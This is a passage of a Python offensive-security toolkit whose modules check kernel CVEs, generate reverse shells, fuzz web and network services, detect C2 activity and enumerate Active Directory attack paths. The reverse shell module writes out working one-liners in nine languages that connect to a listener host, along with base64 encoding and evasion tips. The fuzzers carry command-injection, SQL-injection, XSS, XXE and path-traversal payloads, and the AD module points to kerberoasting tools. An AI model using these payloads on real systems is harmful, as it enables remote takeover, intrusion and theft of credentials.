            ('5.8', 'CVE-2022-0847', 'Dirty Pipe — arbitrary file overwrite'),
            ('5.11', 'CVE-2021-3156', 'Baron Samedit — sudo heap overflow'),
            ('5.13', 'CVE-2022-2588', 'route4 classifier UAF'),
            ('5.15', 'CVE-2022-2602', 'io_uring dirty cow'),
            ('6.1', 'CVE-2023-32233', 'Netfilter nf_tables priv esc'),
            ('5.14', 'CVE-2021-4034', 'PwnKit — polkit priv esc'),
        ]
        
        for max_ver, cve, desc in linux_cves:
            out(f"    [{cve}] {desc} (affects < {max_ver})", C.Y)
        
        # Check SUID binaries
        out(f"\n  [3] SUID Binaries:", C.CY)
        try:
            result = subprocess.run(['find', '/', '-perm', '-4000', '-type', 'f'],
                                   capture_output=True, text=True, timeout=15)
            suid_bins = result.stdout.strip().split('\n')
            dangerous_suid = ['/usr/bin/pkexec', '/usr/bin/sudo', '/usr/bin/passwd',
                            '/usr/bin/chfn', '/usr/bin/chsh', '/usr/bin/newgrp']
            
            for b in suid_bins:
                if b and b not in dangerous_suid:
                    out(f"    [!] Unusual SUID: {b}", C.R)
                    vulns.append(('Unusual SUID', b))
        except:
            out(f"    [-] Cannot scan SUID (permission needed)", C.Y)

    # Summary
    out(f"\n{'='*60}", C.CY)
    out(f"  KERNEL VULNERABILITY RESULTS", C.BOLD + C.CY)
    out(f"  Vulnerabilities: {len(vulns)}", C.R if vulns else C.G)
    
    if vulns:
        out(f"\n  Critical Findings:", C.R)
        for vtype, detail in vulns[:10]:
            out(f"    - [{vtype}] {detail}", C.R)
        out(f"\n  Remediation:", C.Y)
        out(f"  1. Update OS/kernel to latest version", C.W, indent=4)
        out(f"  2. Disable unnecessary services", C.W, indent=4)
        out(f"  3. Enable all security features (ASLR, DEP, HVCI)", C.W, indent=4)
        out(f"  4. Apply vendor patches immediately", C.W, indent=4)

    Report.score("Kernel Vulnerability", max(0, 100 - len(vulns) * 10))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 68: REVERSE SHELL GENERATOR & LISTENER (Attack)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_reverse_shell():
    """Generate reverse shell payloads and start a listener (educational demo)"""
    header("MODULE 68 — REVERSE SHELL GENERATOR & LISTENER")
    print(skull_art())
    breach_alert("CRITICAL")
    out("[!] PAYLOAD GENERATION MODULE — HANDLE WITH EXTREME CAUTION", C.R + C.BOLD)
    out("[!] Educational tool — generates payloads for YOUR OWN penetration testing", C.Y)
    out("[!] Only use on systems you own or have explicit permission to test!\n", C.Y)

    out("  Payload Types:", C.CY)
    out("  [1] Bash (Linux/Mac)", C.W)
    out("  [2] Python (Cross-platform)", C.W)
    out("  [3] PowerShell (Windows)", C.W)
    out("  [4] Netcat (Linux)", C.W)
    out("  [5] Perl (Linux)", C.W)
    out("  [6] PHP (Web)", C.W)
    out("  [7] Ruby (Linux)", C.W)
    out("  [8] Java (Cross-platform)", C.W)
    out("  [9] Node.js (Cross-platform)", C.W)
    out("  [10] All payloads (generate all)", C.W)
    
    choice = input("  Select [1-10]: ").strip() or "1"
    lhost = input("  Listener IP (LHOST): ").strip() or "127.0.0.1"
    lport = input("  Listener Port (LPORT): ").strip() or "4444"

    out(f"\n  Generating payloads for {lhost}:{lport}...\n", C.Y)

    payloads = {
        '1': ('Bash', f'bash -i >& /dev/tcp/{lhost}/{lport} 0>&1'),
        '2': ('Python', f"""python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{lhost}",{lport}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'"""),
        '3': ('PowerShell', f"""powershell -NoP -NonI -W Hidden -Exec Bypass -Command "$client = New-Object System.Net.Sockets.TCPClient('{lhost}',{lport});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{{0}};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}}"""),
        '4': ('Netcat', f'nc -e /bin/sh {lhost} {lport}'),
        '5': ('Perl', f"""perl -e 'use Socket;$i="{lhost}";$p={lport};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");}};'"""),
        '6': ('PHP', f"""php -r '$sock=fsockopen("{lhost}",{lport});exec("/bin/sh -i <&3 >&3 2>&3");'"""),
        '7': ('Ruby', f"""ruby -rsocket -e'f=TCPSocket.open("{lhost}",{lport}).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'"""),
        '8': ('Java', f"""Runtime r = Runtime.getRuntime();Process p = r.exec(new String[]{{"/bin/bash","-c","exec 5<>/dev/tcp/{lhost}/{lport};cat <&5 | while read line; do $line 2>&5 >&5; done"}});"""),
        '9': ('Node.js', f"""node -e "var net=require('net'),sh=require('child_process').spawn('/bin/sh',[]);var c=net.Socket();c.connect({lport},'{lhost}',function(){{c.pipe(sh.stdin);sh.stdout.pipe(c);sh.stderr.pipe(c);}});" """),
    }

    if choice == '10':
        for num, (name, payload) in payloads.items():
            out(f"\n  [{name}] Payload:", C.CY)
            out(f"    {payload[:120]}{'...' if len(payload)>120 else ''}", C.W)
    elif choice in payloads:
        name, payload = payloads[choice]
        out(f"  [{name}] Generated Payload:", C.CY)
        out(f"    {payload}", C.W)
        
        # Copy to clipboard attempt
        out(f"\n  Payload length: {len(payload)} characters", C.W)
        
        # Base64 encoded version
        encoded = base64.b64encode(payload.encode()).decode()
        out(f"\n  Base64 Encoded:", C.CY)
        out(f"    {encoded[:100]}{'...' if len(encoded)>100 else ''}", C.W)
    else:
        out("  [!] Invalid choice", C.R)
        return

    # Listener info
    out(f"\n  {'='*50}", C.CY)
    out(f"  LISTENER SETUP:", C.BOLD + C.CY)
    out(f"  Start listener:", C.W)
    out(f"    nc -lvnp {lport}", C.G)
    out(f"    # or: python -c 'import socket;s=socket.socket();s.bind((\"0.0.0.0\",{lport}));s.listen();c,a=s.accept();print(f\"Connected: {{a}}\")'", C.G)
    
    # Evasion tips
    out(f"\n  EVASION TIPS:", C.BOLD + C.Y)
    out(f"  1. Use encrypted channels (openssl s_client)", C.W, indent=4)
    out(f"  2. Encode payload (base64, hex)", C.W, indent=4)
    out(f"  3. Use legitimate process names", C.W, indent=4)
    out(f"  4. Implement reconnection logic", C.W, indent=4)

    vulns = [('Reverse Shell', f'{payloads.get(choice, ("", ""))[0]} payload generated')]
    Report.score("Reverse Shell", 85)

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 69: ZERO-DAY FUZZING ENGINE (Attack)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_zero_day_fuzz():
    """Fuzz HTTP endpoints to discover unknown vulnerabilities (zero-days)"""
    header("MODULE 69 — ZERO-DAY FUZZING ENGINE")
    breach_alert("HIGH")
    out("  ☣  ZERO-DAY HUNTING MODE — UNDISCOVERED VULNERABILITY SEARCH", C.R + C.BOLD)
    url = input("  Target URL (e.g. http://target/api/v1/users): ").strip()
    if not url.startswith('http'): url = 'https://' + url

    dark_scan_effect(f"[*] Initializing mutation engine for {url}...")
    out(f"\n  Target: {url}", C.Y)

    out("  Fuzz Strategies:", C.CY)
    out("  [1] Parameter Mutation (flip bits, overflow, null)", C.W)
    out("  [2] Type Confusion (string/int/array/object)", C.W)
    out("  [3] Boundary Values (MAX_INT, empty, unicode)", C.W)
    out("  [4] Encoding Attacks (double URL, UTF-7, null bytes)", C.W)
    out("  [5] Full Fuzz (all strategies)", C.W)
    choice = input("  Select [1-5, default=5]: ").strip() or "5"

    iterations = int(input("  Iterations per strategy (default=50): ").strip() or "50")
    out(f"\n  Starting fuzz engine...\n", C.Y)

    vulns = []
    total_tests = 0
    anomalies = []

    # Mutation payloads
    mutation_payloads = [
        ('Integer Overflow', ['2147483647', '-2147483648', '99999999999', '0', '-1', '4294967295']),
        ('Null/Empty', ['', 'null', 'NULL', 'None', 'undefined', 'NaN', 'Infinity', '-Infinity']),
        ('Type Confusion', ['[]', '{}', 'true', 'false', '{"__proto__":{}}', '[0]']),
        ('Unicode/Encoding', ['\u0000', '\uffff', '%00', '%0a', '%0d%0a', '%252e%252e',
                             '\u202e', '\u200f', '\ufffd', '\xe2\x80\xae']),
        ('Path Traversal', ['../../../etc/passwd', '..\\..\\windows\\system32\\config\\sam',
                           '%2e%2e%2f%2e%2e%2f', '....//....//etc/passwd']),
        ('Command Injection', [';id', '|id', '`id`', '$(id)', '\nid', '%0aid',
                              '&&whoami', '||whoami', ';sleep 10', '|sleep 10']),
        ('SQL Injection', ["' OR '1'='1", "1; DROP TABLE users--", "' UNION SELECT null--",
                          "1' AND SLEEP(5)--", "' OR 1=1#", "1\" OR \"1\"=\"1"]),
        ('XSS', ['<script>alert(1)</script>', '"><img src=x onerror=alert(1)>',
                "javascript:alert(1)", "'\"><svg/onload=alert(1)>"]),
        ('SSTI', ['{{7*7}}', '${7*7}', '#{7*7}', '<%=7*7%>', '{7*7}']),
        ('XXE', ['<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>']),
    ]

    strategies = {
        '1': ['Integer Overflow', 'Null/Empty'],
        '2': ['Type Confusion'],
        '3': ['Integer Overflow', 'Null/Empty', 'Unicode/Encoding'],
        '4': ['Unicode/Encoding', 'Path Traversal'],
        '5': [s[0] for s in mutation_payloads],
    }

    active_strategies = strategies.get(choice, strategies['5'])
    base_url = url.split('=')[0] + '=' if '=' in url else url + '?fuzz='
    base_param = url.split('=')[1] if '=' in url else 'test'

    # Get baseline response
    try:
        baseline = requests.get(url, timeout=10)
        baseline_size = len(baseline.text)
        baseline_time = baseline.elapsed.total_seconds()
        baseline_status = baseline.status_code
        out(f"  Baseline: {baseline_status} | {baseline_size} bytes | {baseline_time:.2f}s\n", C.W)
    except:
        baseline_size = 0
        baseline_time = 0
        baseline_status = 0

    for strategy_name, payloads in mutation_payloads:
        if strategy_name not in active_strategies:
            continue
        
        out(f"  [*] Strategy: {strategy_name} ({len(payloads)} payloads):", C.CY)
        
        for payload in payloads:
            total_tests += 1
            if total_tests > iterations * len(active_strategies):
                break
            
            try:
                test_url = base_url + requests.utils.quote(str(payload))
                start_time = time.time()
                r = requests.get(test_url, timeout=15, allow_redirects=False)
                elapsed = time.time() - start_time
                
                # Anomaly detection
                is_anomaly = False
                reasons = []
                
                # Size anomaly (> 50% difference)
                if baseline_size > 0 and abs(len(r.text) - baseline_size) > baseline_size * 0.5:
                    reasons.append(f"size:{baseline_size}->{len(r.text)}")
                    is_anomaly = True
                
                # Time anomaly (> 3x slower = time-based injection)
                if baseline_time > 0 and elapsed > baseline_time * 3:
                    reasons.append(f"time:{baseline_time:.1f}->{elapsed:.1f}s")
                    is_anomaly = True
                    if elapsed > 4 and any(x in str(payload).lower() for x in ['sleep', 'wait', 'delay']):
                        reasons.append("TIME-BASED INJECTION LIKELY!")
                
                # Status code anomaly
                if r.status_code != baseline_status:
                    reasons.append(f"status:{baseline_status}->{r.status_code}")
                    is_anomaly = True
                
                # Error disclosure
                error_patterns = ['traceback', 'exception', 'error', 'warning',
                                 'undefined', 'stack trace', 'debug', 'internal']
                found_errors = [e for e in error_patterns if e in r.text.lower()]
                if found_errors:
                    reasons.append(f"errors:{found_errors[:2]}")
                    is_anomaly = True
                
                if is_anomaly:
                    out(f"    [+] ANOMALY: {str(payload)[:40]}", C.R + C.BOLD)
                    out(f"        Reasons: {', '.join(reasons)}", C.Y)
                    anomalies.append((strategy_name, payload, reasons))
                    vulns.append((f'Zero-Day ({strategy_name})', str(payload)[:40]))
                else:
                    out(f"    [-] {str(payload)[:40]}... -> {r.status_code} ({elapsed:.2f}s)", C.DIM)
            except requests.exceptions.Timeout:
                out(f"    [+] TIMEOUT: {str(payload)[:40]} — possible DoS!", C.R)
                vulns.append(('DoS/Timeout', str(payload)[:40]))
            except:
                pass

    # Summary
    out(f"\n{'='*60}", C.CY)
    out(f"  ZERO-DAY FUZZING RESULTS", C.BOLD + C.CY)
    out(f"  Total tests: {total_tests}", C.W)
    out(f"  Anomalies: {len(anomalies)}", C.R if anomalies else C.G)
    out(f"  Potential zero-days: {len(vulns)}", C.R if vulns else C.G)
    
    if anomalies:
        out(f"\n  Anomalies Found:", C.R)
        for strategy, payload, reasons in anomalies[:10]:
            out(f"    [{strategy}] {str(payload)[:40]} -> {', '.join(reasons)}", C.R)
        out(f"\n  Next Steps:", C.Y)
        out(f"  1. Manually verify each anomaly", C.W, indent=4)
        out(f"  2. Create targeted PoC for confirmed issues", C.W, indent=4)
        out(f"  3. Check CVE databases for similar issues", C.W, indent=4)

    Report.score("Zero-Day Fuzz", max(0, 100 - len(vulns) * 8))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 70: C2 (COMMAND & CONTROL) FRAMEWORK DETECTOR (Forensics)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_c2_detect():
    """Detect C2 (Command & Control) communication patterns on the local system"""
    header("MODULE 70 — C2 FRAMEWORK DETECTOR")
    breach_alert("CRITICAL")
    out("  ☠  THREAT HUNTING — C2 BEACON DETECTION ACTIVE", C.R + C.BOLD)
    out("[!] Scanning YOUR system for C2 communication patterns\n", C.Y)
    dark_scan_effect("[*] Probing network stack for suspicious beacons...")
    vulns = []

    # 1. Suspicious network connections
    out("  [1] Suspicious Network Connections:", C.CY)
    try:
        result = subprocess.run(['netstat', '-ano'], capture_output=True, text=True, timeout=15)
        connections = result.stdout.strip().split('\n')
        
        suspicious_ports = {
            '4444': 'Metasploit default', '5555': 'Common RAT',
            '8080': 'Cobalt Strike HTTP', '8443': 'Cobalt Strike HTTPS',
            '4433': 'Generic C2', '1234': 'Basic backdoor',
            '6667': 'IRC C2 channel', '6697': 'IRC SSL C2',
            '1337': 'Common hacker port', '31337': 'Back Orifice',
            '9001': 'Tor/C2', '9050': 'Tor SOCKS',
            '53': 'DNS tunneling C2', '443': 'HTTPS C2 (encrypted)',
        }
        
        c2_connections = []
        for line in connections:
            parts = line.split()
            if len(parts) >= 4 and 'ESTABLISHED' in line:
                local_addr = parts[1] if len(parts) > 1 else ''
                remote_addr = parts[2] if len(parts) > 2 else ''
                pid = parts[4] if len(parts) > 4 else '?'
                
                remote_port = remote_addr.split(':')[-1] if ':' in remote_addr else ''
                
                if remote_port in suspicious_ports:
                    out(f"    [+] SUSPICIOUS: {remote_addr} (PID:{pid}) — {suspicious_ports[remote_port]}", C.R)
                    c2_connections.append((remote_addr, pid, suspicious_ports[remote_port]))
                    vulns.append(('C2 Port', f'{remote_addr} ({suspicious_ports[remote_port]})'))
                
                # Check for non-standard ports
                if remote_port.isdigit() and int(remote_port) > 10000 and remote_port not in ['49152', '49153', '49154']:
                    c2_connections.append((remote_addr, pid, 'High port'))
        
        if not c2_connections:
            out(f"    [-] No suspicious connections found", C.G)
        else:
            out(f"    [!] {len(c2_connections)} suspicious connection(s) detected", C.R)
    except Exception as e:
        out(f"    [!] Error: {e}", C.R)

    # 2. Beacon detection (periodic connections)
    out(f"\n  [2] Beacon Pattern Detection:", C.CY)
    out("    Monitoring for 10 seconds to detect periodic beacons...", C.Y)
    
    try:
        import collections
        connections_log = collections.Counter()
        
        for _ in range(5):  # 5 samples over 10 seconds
            result = subprocess.run(['netstat', '-ano'], capture_output=True, text=True, timeout=5)
            for line in result.stdout.split('\n'):
                if 'ESTABLISHED' in line:
                    parts = line.split()
                    if len(parts) >= 3:
                        remote = parts[2]
                        connections_log[remote] += 1
            time.sleep(2)
        
        # Find connections that appear in multiple samples (potential beacons)
        beacons = {addr: count for addr, count in connections_log.items() if count >= 3}
        if beacons:
            out(f"    [+] POTENTIAL BEACONS (seen in multiple samples):", C.R + C.BOLD)
            for addr, count in beacons.items():
                out(f"        {addr} — seen {count}/5 times", C.R)
                vulns.append(('Beacon Pattern', f'{addr} ({count}/5 samples)'))
        else:
            out(f"    [-] No beacon patterns detected", C.G)
    except:
        pass

    # 3. Suspicious process analysis
    out(f"\n  [3] C2-Related Process Detection:", C.CY)
    c2_tools = {
        'cobaltstrike': 'Cobalt Strike beacon',
        'meterpreter': 'Metasploit Meterpreter',
        'mimikatz': 'Credential dumper',
        'empire': 'PowerShell Empire',
        'sliver': 'Sliver C2',
        'havoc': 'Havoc C2',
        'bruteratel': 'Brute Ratel',
        'covenant': 'Covenant C2',
        'poshc2': 'PoshC2',
        'merlin': 'Merlin C2',
        'caldera': 'Caldera',
        'agent': 'Generic agent',
        'beacon': 'C2 beacon',
        'implant': 'C2 implant',
    }
    
    try:
        result = subprocess.run(['tasklist', '/FO', 'CSV', '/NH'],
                               capture_output=True, text=True, timeout=10)
        processes = result.stdout.strip().split('\n')
        
        for proc in processes:
            proc_lower = proc.lower()
            for tool_name, desc in c2_tools.items():
                if tool_name in proc_lower:
                    out(f"    [+] C2 TOOL: {proc[:60]} — {desc}", C.R + C.BOLD)
                    vulns.append(('C2 Tool Detected', f'{tool_name}: {desc}'))
        
        # Check for suspicious PowerShell
        for proc in processes:
            if 'powershell' in proc.lower():
                if any(x in proc.lower() for x in ['-enc', '-encodedcommand', '-w hidden',
                                                    'bypass', 'downloadstring', 'invoke-',
                                                    'iex', 'invoke-expression']):
                    out(f"    [+] Suspicious PowerShell: {proc[:60]}", C.R)
                    vulns.append(('Malicious PowerShell', proc[:60]))
    except:
        pass

    # 4. Check for C2 artifacts in common locations
    out(f"\n  [4] C2 Artifact Scan:", C.CY)
    c2_artifact_paths = [
        (os.path.expanduser('~\\AppData\\Local\\Temp'), 'Temp directory'),
        (os.path.expanduser('~\\AppData\\Roaming'), 'Roaming AppData'),
        (os.path.expanduser('~\\AppData\\Local'), 'Local AppData'),
    ]
    
    c2_file_patterns = ['beacon', 'payload', 'implant', 'shell', 'reverse',
                       'meterpreter', 'cobalt', 'stage', 'loader', 'dropper']
    
    for dir_path, desc in c2_artifact_paths:
        if os.path.isdir(dir_path):
            try:
                files = os.listdir(dir_path)
                for f in files:
                    f_lower = f.lower()
                    for pattern in c2_file_patterns:
                        if pattern in f_lower:
                            full_path = os.path.join(dir_path, f)
                            out(f"    [+] C2 Artifact: {full_path}", C.R)
                            vulns.append(('C2 Artifact', full_path))
            except:
                pass

    # 5. DNS tunneling detection
    out(f"\n  [5] DNS Tunneling Detection:", C.CY)
    try:
        result = subprocess.run(['ipconfig', '/displaydns'], capture_output=True, text=True, timeout=10)
        dns_entries = result.stdout
        
        # Look for unusually long domain names (DNS tunneling indicator)
        domains = re.findall(r'[a-zA-Z0-9\-\.]{20,}\.[a-zA-Z]{2,}', dns_entries)
        suspicious_dns = [d for d in domains if len(d) > 40 or d.count('.') > 5]
        
        if suspicious_dns:
            out(f"    [+] Possible DNS tunneling domains:", C.R)
            for d in suspicious_dns[:5]:
                out(f"        {d}", C.R)
                vulns.append(('DNS Tunneling', d))
        else:
            out(f"    [-] No DNS tunneling indicators", C.G)
    except:
        pass

    # Summary
    out(f"\n{'='*60}", C.CY)
    out(f"  C2 DETECTION RESULTS", C.BOLD + C.CY)
    out(f"  Indicators: {len(vulns)}", C.R if vulns else C.G)
    
    if vulns:
        out(f"\n  CRITICAL FINDINGS:", C.R + C.BOLD)
        for vtype, detail in vulns[:10]:
            out(f"    - [{vtype}] {detail}", C.R)
        out(f"\n  Immediate Actions:", C.Y)
        out(f"  1. Isolate the system from network", C.W, indent=4)
        out(f"  2. Kill suspicious processes", C.W, indent=4)
        out(f"  3. Block C2 IPs at firewall", C.W, indent=4)
        out(f"  4. Capture memory dump for forensics", C.W, indent=4)
        out(f"  5. Report to incident response team", C.W, indent=4)
    else:
        out(f"\n  [+] No C2 activity detected — system appears clean", C.G + C.BOLD)

    Report.score("C2 Detection", max(0, 100 - len(vulns) * 15))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 71: MEMORY CORRUPTION FUZZER (Attack)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_memory_fuzz():
    """Fuzz network services for memory corruption vulnerabilities"""
    header("MODULE 71 — MEMORY CORRUPTION FUZZER")
    target = input("  Target host: ").strip() or "127.0.0.1"
    port = int(input("  Target port (default=80): ").strip() or "80")

    out(f"\nFuzzing {target}:{port} for memory corruption...\n", C.Y)
    vulns = []

    # Fuzz patterns
    fuzz_vectors = {
        'Buffer Overflow (Stack)': [
            b'A' * 100, b'A' * 500, b'A' * 1000, b'A' * 5000,
            b'A' * 10000, b'A' * 50000, b'\x41' * 65535,
            b'A' * 100 + b'\x00' * 100,  # Null after overflow
        ],
        'Buffer Overflow (Heap)': [
            b'\x42' * 256 + b'\x43' * 256,
            b'\x00' * 1000, b'\xff' * 1000,
            b'%x' * 200,  # Format string
            b'%n' * 100,  # Write primitive
            b'%s' * 100,  # Read primitive
        ],
        'Integer Overflow': [
            b'\x7f\xff\xff\xff',  # INT_MAX
            b'\x80\x00\x00\x00',  # INT_MIN
            b'\xff\xff\xff\xff',  # UINT_MAX
            b'\x00\x00\x00\x00',  # Zero
            b'\xff' * 8,  # 64-bit max
        ],
        'Format String': [
            b'%x.' * 50,
            b'%p.' * 50,
            b'%s.' * 50,
            b'%n.' * 50,
            b'AAAA' + b'%08x.' * 20,
            b'%1$d %2$d %3$d %4$d %5$d',
            b'%' + b'0' * 500 + b'd',
        ],
        'Use-After-Free Patterns': [
            b'\x41' * 64 + b'\x42' * 64,
            b'\x00' * 64 + b'\x41' * 64,
            b'\xff' * 32 + b'\x00' * 32 + b'\xff' * 32,
        ],
        'Unicode/Encoding Attacks': [
            '\u0041' * 1000,  # Wide char A
            '%u4141' * 500,    # Unicode escape
            '\xc0\xaf' * 500, # Overlong UTF-8
            '\xed\xa0\x80' * 100,  # UTF-16 surrogate
        ],
    }

    # HTTP-based fuzzing
    out("  [*] HTTP Fuzzing:", C.CY)
    for category, payloads in fuzz_vectors.items():
        out(f"\n    [{category}]:", C.W)
        for i, payload in enumerate(payloads):
            try:
                # Try as raw body
                payload_bytes = payload if isinstance(payload, bytes) else payload.encode('utf-8', errors='surrogateescape')
                
                r = requests.post(f"http://{target}:{port}/",
                                data=payload_bytes,
                                headers={'Content-Type': 'application/octet-stream',
                                        'Content-Length': str(len(payload_bytes))},
                                timeout=5)
                
                # Check for crash indicators
                if r.status_code >= 500:
                    out(f"      [+] CRASH? Status {r.status_code} | Size {len(payload_bytes)}", C.R)
                    vulns.append((category, f"HTTP {r.status_code} @ {len(payload_bytes)} bytes"))
                elif r.status_code == 413:
                    out(f"      [+] Payload too large ({len(payload_bytes)} bytes) — size limit", C.Y)
                elif r.status_code == 400:
                    out(f"      [!] Malformed ({len(payload_bytes)} bytes) — parser issue?", C.Y)
                else:
                    out(f"      [-] {len(payload_bytes)} bytes -> {r.status_code}", C.DIM)
                
                # Also try as URL parameter
                try:
                    param_val = requests.utils.quote(payload_bytes[:200].decode('latin-1'))
                    r2 = requests.get(f"http://{target}:{port}/?input={param_val}", timeout=5)
                    if r2.status_code >= 500:
                        out(f"      [+] URL CRASH? Status {r2.status_code}", C.R)
                        vulns.append((category, f"URL GET crash"))
                except:
                    pass

            except requests.exceptions.ConnectionError:
                out(f"      [+] CONNECTION RESET @ {len(payload)} bytes — POSSIBLE CRASH!", C.R + C.BOLD)
                vulns.append((category, f"Connection reset @ {len(payload)} bytes"))
            except requests.exceptions.Timeout:
                out(f"      [+] TIMEOUT @ {len(payload)} bytes — possible infinite loop", C.Y)
                vulns.append((category, f"Timeout @ {len(payload)} bytes"))
            except:
                pass

    # Raw socket fuzzing
    out(f"\n  [*] Raw Socket Fuzzing:", C.CY)
    raw_payloads = [
        b'\x00' * 1024,
        b'\xff' * 1024,
        b'\x41' * 4096,
        b'\x41' * 65535,
        b'\x00\x00\x00\x00' * 1000,
    ]
    
    for payload in raw_payloads:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(5)
            sock.connect((target, port))
            sock.send(payload)
            response = sock.recv(4096)
            sock.close()
            out(f"      [-] {len(payload)} bytes -> {len(response)} response", C.DIM)
        except ConnectionRefusedError:
            out(f"      [!] Connection refused", C.Y)
            break
        except socket.timeout:
            out(f"      [+] TIMEOUT @ {len(payload)} raw bytes", C.Y)
        except ConnectionResetError:
            out(f"      [+] RESET @ {len(payload)} raw bytes — CRASH?", C.R)
            vulns.append(('Raw Socket', f"Reset @ {len(payload)} bytes"))
        except:
            pass

    # Summary
    out(f"\n{'='*60}", C.CY)
    out(f"  MEMORY CORRUPTION FUZZ RESULTS", C.BOLD + C.CY)
    total_tests = sum(len(v) for v in fuzz_vectors.values()) + len(raw_payloads)
    out(f"  Total tests: {total_tests}", C.W)
    out(f"  Potential crashes: {len(vulns)}", C.R if vulns else C.G)
    
    if vulns:
        out(f"\n  Crash Indicators:", C.R)
        for vtype, detail in vulns[:10]:
            out(f"    - [{vtype}] {detail}", C.R)
        out(f"\n  Next Steps:", C.Y)
        out(f"  1. Reproduce crash with exact payload", C.W, indent=4)
        out(f"  2. Attach debugger (WinDbg/GDB)", C.W, indent=4)
        out(f"  3. Analyze crash dump for exploitability", C.W, indent=4)
        out(f"  4. Check for ASLR/DEP/Canary bypass", C.W, indent=4)

    Report.score("Memory Corruption", max(0, 100 - len(vulns) * 10))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 72: ACTIVE DIRECTORY ATTACK PATH (Attack)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_ad_attack_path():
    """Enumerate Active Directory attack paths — Kerberoasting, AS-REP Roasting, DCSync"""
    header("MODULE 72 — ACTIVE DIRECTORY ATTACK PATH")
    
    out("  Attack Path Analysis:", C.CY)
    out("  [1] Domain Discovery", C.W)
    out("  [2] Kerberoasting Detection", C.W)
    out("  [3] AS-REP Roasting Detection", C.W)
    out("  [4] DCSync Vulnerability Check", C.W)
    out("  [5] ACL Abuse Paths", C.W)
    out("  [6] Full AD Attack Assessment", C.W)
    choice = input("  Select [1-6, default=6]: ").strip() or "6"

    out(f"\n  Analyzing Active Directory attack paths...\n", C.Y)
    vulns = []

    # 1. Domain Discovery
    out("  [1] Domain Discovery:", C.CY)
    try:
        # Find domain controllers via DNS
        result = subprocess.run(['nslookup', '-type=SRV', '_ldap._tcp.dc._msdcs.' + os.environ.get('USERDNSDOMAIN', 'local')],
                               capture_output=True, text=True, timeout=10)
        if 'SRV' in result.stdout or 'service' in result.stdout.lower():
            out(f"    [+] Domain Controllers found:", C.G)
            for line in result.stdout.split('\n'):
                if 'name' in line.lower() and '=' in line:
                    out(f"        {line.strip()}", C.W)
            vulns.append(('Domain Found', 'DC discovered'))
        else:
            out(f"    [-] No SRV records found", C.DIM)
    except:
        out(f"    [-] DNS lookup failed", C.DIM)

    # Check current domain/user context
    try:
        result = subprocess.run(['whoami', '/all'], capture_output=True, text=True, timeout=10)
        domain_info = result.stdout
        if 'Domain' in domain_info:
            for line in domain_info.split('\n'):
                if any(x in line.lower() for x in ['domain', 'sid', 'user', 'group']):
                    out(f"    {line.strip()}", C.W)
    except:
        pass

    # 2. Kerberoasting
    if choice in ['2', '6']:
        out(f"\n  [2] Kerberoasting Detection:", C.CY)
        out("    Checking for accounts with SPNs (Kerberoastable)...", C.Y)
        
        try:
            result = subprocess.run(['powershell', '-Command',
                "Get-ADUser -Filter {ServicePrincipalName -ne '$null'} -Properties ServicePrincipalName | "
                "Select-Object Name, ServicePrincipalName | Format-Table -AutoSize"],
                capture_output=True, text=True, timeout=15)
            
            if result.stdout.strip() and '----' in result.stdout:
                out(f"    [+] Kerberoastable accounts found:", C.R + C.BOLD)
                lines = [l for l in result.stdout.split('\n') if l.strip() and '----' not in l and 'Name' not in l]
                for line in lines[:10]:
                    out(f"        {line.strip()}", C.R)
                    vulns.append(('Kerberoastable', line.strip()[:50]))
                
                out(f"\n    Attack: Request TGS tickets and crack offline", C.Y)
                out(f"    Tool: Rubeus kerberoast /format:hashcat", C.W, indent=4)
            else:
                out(f"    [-] No SPN accounts found or AD module not available", C.G)
        except:
            out(f"    [-] Active Directory module not available", C.Y)
            # Fallback: check with setspn
            try:
                domain = os.environ.get('USERDNSDOMAIN', '')
                if domain:
                    result = subprocess.run(['setspn', '-Q', '*/*'],
                                           capture_output=True, text=True, timeout=15)
                    if result.stdout.strip():
                        spn_count = len([l for l in result.stdout.split('\n') if '/' in l])
                        out(f"    [+] {spn_count} SPNs found via setspn", C.Y)
            except:
                pass

    # 3. AS-REP Roasting
    if choice in ['3', '6']:
        out(f"\n  [3] AS-REP Roasting Detection:", C.CY)
